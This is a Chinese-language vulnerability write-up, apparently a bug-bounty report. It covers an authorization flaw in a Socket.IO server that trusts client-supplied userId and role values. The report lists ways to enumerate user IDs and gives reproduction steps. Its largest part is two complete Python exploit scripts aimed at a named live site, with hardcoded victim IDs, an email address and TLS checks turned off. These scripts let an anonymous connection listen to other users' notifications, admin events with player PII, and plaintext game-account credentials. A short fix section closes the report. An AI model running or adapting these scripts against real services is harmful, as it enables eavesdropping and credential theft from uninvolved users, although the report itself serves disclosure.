# Socket.IO 未认证 userId/role 自报 → 匿名越权订阅任意用户/管理员事件流

## 前置条件
- 目标开放 `wss://<TARGET>/socket.io/?EIO=4&transport=websocket`（Engine.IO v4），握手只需带同源 `Origin: https://<TARGET>`，**无需任何 Cookie/账号/会话**。
- 需要知道受害用户的 24 位 Mongo `_id`。匿名获取途径：
  - `/api/v1/user/check-availability` 与 `/api/v1/user/forgot-password` 的 200/404 差分（枚举 oracle）；
  - 公开排行榜 / affiliate 等页面直接泄露 `_id`；
  - 自己匿名铸一个号（如 drawing/guest-entries 链）拿配对的 `_id`/`email` 做验证。
- `pip install websockets requests`（脚本用 `websockets` 新版 `additional_headers` 参数）。

## 原理
Socket.IO 服务端在握手对象和 `authenticate` 事件里**完全信任客户端自报的 `userId`/`role`**：
不校验该 `_id` 是否与当前连接的任何会话/JWT 绑定，也不校验其存在性，直接把 socket join 进
该用户房间；自报 `role:"ADMIN"` 还会加入员工侧事件房间。于是任何匿名连接都能实时旁听：
- 任意用户的定向通知（`general` 事件等）；
- 员工侧 admin 事件（`game_account_request` 等，含玩家 userId/姓名/邮箱/requestId）；
- `recharge_status_updated` / `withdrawal_status_updated` 等资金状态事件；
- `game_account_approved` 事件（前端直接展示 `generatedUsername`/`generatedPassword`）
  —— 订阅任意用户房间并等其游戏账号审批通过，即可**静默收割明文游戏账号凭证**，受害者零交互、无需登录。

## 复现步骤

### A. 匿名旁听指定用户的定向通知（用户房间越权）
1. 握手：`GET wss://<TARGET>/socket.io/?EIO=4&transport=websocket`（Upgrade: websocket，`Origin: https://<TARGET>`，无 Cookie）→ 首帧 `0{"sid":"...","upgrades":[],"pingInterval":25000,...}`
2. 发：`40{"userId":"<victim 24-hex _id>","role":"USER"}`（_id 任意填）→ 收 `40{"sid":"..."}`（命名空间连接完成，服务端不校验 _id 归属）
3. 发：`42["authenticate",{"userId":"<victim _id>","role":"USER"}]` → 无报错、连接保持，即已入受害者房间
4. 另开 HTTP 通道触发受害者定向通知：`POST /api/v1/user/forgot-password {"email":"<victim 邮箱>"}` → HTTP 200 `{"message":"Password reset mail has been sent on your mail id"}`
5. **判据**：数秒内（实测 7.9s）ws 收到 `42["general",{"id":"...","type":"general","title":"Password Reset Requested","message":"A password reset was requested for your account..."}]`
6. **阴性对照（必做）**：同流程但 userId 用随机 24-hex → 只收到全站 `jackpot_updated` 广播、**无 general**。证明事件确实因自报 userId 加入用户房间所致，而非广播。

### B. 自报 role:ADMIN 旁听员工事件流（垂直越权）
1. 同上握手 + `40`，随后发 `42["authenticate",{"userId":"<任意>","role":"ADMIN"}]`
2. 触发一个会产生员工侧事件的动作（需任意已登录会话）：`POST /api/v1/game-accounts/request-new {"gameId":"<24-hex>"}`
3. **判据**：匿名 ws 收到 `42["game_account_request",{"requestId":"...","userId":"...","userName":"<玩家姓名>","userEmail":"<玩家邮箱>","gameName":"...","gameId":"..."}]` —— 员工侧事件把玩家 PII 推给了匿名连接。

### C. 用实测脚本
`ws_test.py` 四个用例（C1 匿名伪造 / C2 匿名随机阴性 / C3 真 Cookie 阳性 / C4 带 Cookie 伪造他人），
`ws_admin.py` 自报 ADMIN 旁听。只跑 C1/C2 与 ADMIN 用例不需要任何 Cookie 文件：

```bash
python ws_test.py all          # 或 c1 / c2
python ws_admin.py ADMIN
```

## 失败时常见原因
- 连上但收不到 `general`：userId 与触发邮箱不属于同一账号（_id ≠ 该邮箱的用户）；先自己铸号拿配对 `_id`/`email` 再测。
- `0{...}` 后发 `40` 无响应或被断：握手头缺 `Origin`（服务端校验 CORS/同源），带上 `Origin: https://<TARGET>`。
- 收到裸 `2`（Engine.IO ping）不回 `3`（pong）会被服务端踢线 —— 脚本已自动回 pong，手工测时要记得回。
- 本机有系统代理时务必 `proxy=None` 直连，走代理可能导致 wss 握手失败或事件延迟。
- `ws_test.py` 的 C3/C4 用例需要 `../i4080/b_cookies.txt`（Netscape 格式 Cookie）；没有该文件时只跑 C1/C2。
- 目标若对 websocket 路径加了鉴权中间件/first-packet 校验（收 `0` 前先要求 token），此路线不适用。

## 附：实测脚本（原样保留）

### ws_test.py
```python
#!/usr/bin/env python3
"""Socket.IO v4 over raw websocket: test whether server trusts client-supplied userId.
Cases: anon forged B / anon random / cookieB real B / cookieB forged A.
Trigger: POST /api/v1/user/forgot-password for B's email (known to emit 'general' to B's room).
"""
import asyncio, json, ssl, sys, time, uuid, os
import websockets
import requests

BASE = "https://gtoarcade.com"
WS = "wss://gtoarcade.com/socket.io/?EIO=4&transport=websocket"
UA = os.environ.get("ARTEX_UA") or "Mozilla/5.0"

B_ID = "6aeb290c119c7488d4611c6d"
B_EMAIL = "qa37981793796195@fldubai.com"
A_ID = "6aeb2afc119c7488d4613246"

def load_netscape(p):
    pairs = []
    for line in open(p, encoding="utf-8", errors="replace"):
        line = line.rstrip("\n")
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_"):]
        elif line.startswith("#") or not line.strip():
            continue
        f = line.split("\t")
        if len(f) >= 7:
            pairs.append(f[5] + "=" + f[6])
    return "; ".join(pairs)

def trigger_forgot(email):
    t0 = time.time()
    try:
        r = requests.post(BASE + "/api/v1/user/forgot-password",
                          json={"email": email},
                          headers={"User-Agent": UA, "Content-Type": "application/json",
                                   "Origin": BASE, "Referer": BASE + "/"},
                          timeout=25, verify=False,
                          proxies={"http": None, "https": None})
        print(f"[trigger {time.time()-t0:.1f}s] forgot-password({email}) -> {r.status_code} {r.text[:200]!r}", flush=True)
    except Exception as e:
        print(f"[trigger {time.time()-t0:.1f}s] ERR {type(e).__name__}: {e}", flush=True)

async def case(label, auth, cookie, trigger_email=None, seconds=22):
    print(f"\n===== {label} | auth={auth} | cookie={'yes' if cookie else 'NO'} =====", flush=True)
    hdrs = {"User-Agent": UA, "Origin": BASE, "Referer": BASE + "/",
            "Accept-Language": "en-US,en;q=0.9"}
    if cookie:
        hdrs["Cookie"] = cookie
    ctx = ssl._create_unverified_context()
    frames = []
    try:
        async with websockets.connect(WS, additional_headers=hdrs, ssl=ctx,
                                      proxy=None, open_timeout=25,
                                      ping_interval=None, close_timeout=5) as ws:
            first = await asyncio.wait_for(ws.recv(), timeout=15)
            print(f"[open] {first[:300]!r}", flush=True)
            if not first.startswith("0"):
                print("  !! no engine.io open packet", flush=True)
                return frames
            pkt = "40" + (json.dumps(auth, separators=(",", ":")) if auth else "")
            await ws.send(pkt)
            print(f"[>>] {pkt}", flush=True)
            t0 = time.time()
            triggered = False
            got_connect = False
            while time.time() - t0 < seconds:
                if trigger_email and not triggered and time.time() - t0 > 2.0:
                    trigger_forgot(trigger_email)
                    triggered = True
                try:
                    msg = await asyncio.wait_for(ws.recv(), timeout=3)
                except asyncio.TimeoutError:
                    continue
                except Exception as e:
                    print(f"  [recv err] {type(e).__name__}: {e}", flush=True)
                    break
                print(f"[{time.time()-t0:5.1f}s <<] {msg[:800]!r}", flush=True)
                frames.append(msg)
                if msg.startswith("40") and not got_connect:
                    got_connect = True
                    # emit authenticate exactly like the frontend does (no ack id)
                    authpkt = "42" + json.dumps(["authenticate", auth or {}], separators=(",", ":"))
                    await ws.send(authpkt)
                    print(f"[>>] {authpkt}", flush=True)
                elif msg == "2":
                    await ws.send("3")
                    print("[>>] 3 (pong)", flush=True)
            try:
                await ws.send("41")
            except Exception:
                pass
    except Exception as e:
        print(f"  [connect err] {type(e).__name__}: {e}", flush=True)
    return frames

async def main():
    which = sys.argv[1] if len(sys.argv) > 1 else "all"
    here = os.path.dirname(os.path.abspath(__file__))
    b_cookie = load_netscape(os.path.join(here, "..", "i4080", "b_cookies.txt"))
    results = {}
    if which in ("all", "c1"):
        results["C1_anon_forged_B"] = await case(
            "C1 anon ws connect auth=forged B + emit authenticate", {"userId": B_ID, "role": "USER"}, None,
            trigger_email=B_EMAIL)
    if which in ("all", "c2"):
        results["C2_anon_random"] = await case(
            "C2 anon ws connect auth=random+emit authenticate", {"userId": uuid.uuid4().hex[:24], "role": "USER"}, None,
            trigger_email=B_EMAIL, seconds=16)
    if which in ("all", "c3"):
        results["C3_cookieB_realB"] = await case(
            "C3 cookieB ws connect auth=B (positive control)", {"userId": B_ID, "role": "USER"}, b_cookie,
            trigger_email=B_EMAIL)
    if which in ("all", "c4"):
        results["C4_cookieB_forged_A"] = await case(
            "C4 cookieB ws connect auth=forged A", {"userId": A_ID, "role": "USER"}, b_cookie,
            trigger_email=B_EMAIL, seconds=16)
    print("\n=== RESULTS ===", flush=True)
    for k, v in results.items():
        print(k, "frames:", v, flush=True)

if __name__ == "__main__":
    asyncio.run(main())
```

### ws_admin.py
```python
#!/usr/bin/env python3
"""Test admin-room spoof: anon ws emits authenticate{userId,role:ADMIN}, then trigger
self-built account action (game-accounts/request-new) and watch for admin events."""
import asyncio, json, ssl, sys, time, os
import websockets
import requests

BASE = "https://gtoarcade.com"
WS = "wss://gtoarcade.com/socket.io/?EIO=4&transport=websocket"
UA = os.environ.get("ARTEX_UA") or "Mozilla/5.0"
B_ID = "6aeb290c119c7488d4611c6d"
GAME_ID = "6ad39912b7d20ea10de107cf"

def load_netscape(p):
    pairs = []
    for line in open(p, encoding="utf-8", errors="replace"):
        line = line.rstrip("\n")
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_"):]
        elif line.startswith("#") or not line.strip():
            continue
        f = line.split("\t")
        if len(f) >= 7:
            pairs.append(f[5] + "=" + f[6])
    return "; ".join(pairs)

def http_post(path, body, cookie):
    try:
        r = requests.post(BASE + path, json=body,
                          headers={"User-Agent": UA, "Content-Type": "application/json",
                                   "Origin": BASE, "Referer": BASE + "/", "Cookie": cookie},
                          timeout=25, verify=False, proxies={"http": None, "https": None})
        print(f"[trigger] POST {path} -> {r.status_code} {r.text[:500]!r}", flush=True)
        return r
    except Exception as e:
        print(f"[trigger] ERR {type(e).__name__}: {e}", flush=True)

async def run(label, auth, cookie, trigger, seconds=24):
    print(f"\n===== {label} | auth={auth} =====", flush=True)
    hdrs = {"User-Agent": UA, "Origin": BASE, "Referer": BASE + "/"}
    if cookie:
        hdrs["Cookie"] = cookie
    ctx = ssl._create_unverified_context()
    frames = []
    try:
        async with websockets.connect(WS, additional_headers=hdrs, ssl=ctx, proxy=None,
                                      open_timeout=25, ping_interval=None, close_timeout=5) as ws:
            first = await asyncio.wait_for(ws.recv(), timeout=15)
            print(f"[open] {first[:200]!r}", flush=True)
            await ws.send("40")
            t0 = time.time()
            done_auth = False
            fired = False
            while time.time() - t0 < seconds:
                if not done_auth:
                    try:
                        m = await asyncio.wait_for(ws.recv(), timeout=3)
                        print(f"[{time.time()-t0:4.1f}s <<] {m[:300]!r}", flush=True)
                        frames.append(m)
                        if m.startswith("40"):
                            ap = "42" + json.dumps(["authenticate", auth], separators=(",", ":"))
                            await ws.send(ap)
                            print(f"[>>] {ap}", flush=True)
                            done_auth = True
                            if m == "2":
                                await ws.send("3")
                    except asyncio.TimeoutError:
                        continue
                if done_auth and not fired and time.time() - t0 > 2.0:
                    trigger()
                    fired = True
                try:
                    m = await asyncio.wait_for(ws.recv(), timeout=2)
                except asyncio.TimeoutError:
                    continue
                except Exception as e:
                    print(f"  [recv err] {e}", flush=True); break
                print(f"[{time.time()-t0:4.1f}s <<] {m[:900]!r}", flush=True)
                frames.append(m)
                if m == "2":
                    await ws.send("3")
    except Exception as e:
        print(f"  [connect err] {type(e).__name__}: {e}", flush=True)
    return frames

async def main():
    here = os.path.dirname(os.path.abspath(__file__))
    b_cookie = load_netscape(os.path.join(here, "..", "i4080", "b_cookies.txt"))
    role = sys.argv[1] if len(sys.argv) > 1 else "ADMIN"
    auth = {"userId": B_ID, "role": role}
    trig = lambda: http_post("/api/v1/game-accounts/request-new", {"gameId": GAME_ID}, b_cookie)
    fr = await run(f"anon ws authenticate role={role} + own request-new", auth, None, trig, seconds=26)
    print("\n=== FRAMES ===", flush=True)
    for f in fr: print(f, flush=True)

if __name__ == "__main__":
    asyncio.run(main())
```

## 修复方向（供报告引用）
服务端在连接/`authenticate` 阶段必须用**服务端会话**（JWT/Cookie 解出的身份）决定 `userId`/`role`，
忽略或校验客户端自报值；房间 join 只允许自己；admin 房间校验 role 来自服务端凭证。